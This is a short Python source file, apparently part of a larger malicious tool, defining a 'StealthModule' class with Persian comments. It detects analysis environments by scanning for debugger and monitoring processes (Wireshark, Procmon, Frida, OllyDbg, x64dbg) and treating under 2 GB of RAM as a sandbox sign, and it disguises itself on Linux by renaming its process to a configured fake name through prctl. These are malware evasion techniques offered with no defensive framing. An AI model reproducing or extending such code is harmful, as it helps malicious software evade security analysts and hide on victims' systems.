import platform
import psutil
import os

class StealthModule:
    def __init__(self, config):
        self.config = config
    
    def is_analysis_env(self) -> bool:
        # بررسی وجود فرآیندهای دیباگر
        for proc in psutil.process_iter(['name']):
            name = proc.info['name'].lower()
            if any(x in name for x in ['wireshark', 'procmon', 'frida', 'ollydbg', 'x64dbg']):
                return True
        # بررسی حجم RAM (کمتر از 2GB نشانه سندباکس)
        mem = psutil.virtual_memory().total / (1024**3)
        if mem < 2:
            return True
        return False
    
    def rename_process(self):
        """تغییر نام فرآیند به یک اسم معمولی"""
        if platform.system() == "Linux":
            import ctypes
            libc = ctypes.CDLL("libc.so.6")
            argv = (ctypes.c_char_p * 1)(self.config.FAKE_PROCESS_NAME.encode())
            libc.prctl(15, ctypes.addressof(argv), 0, 0, 0)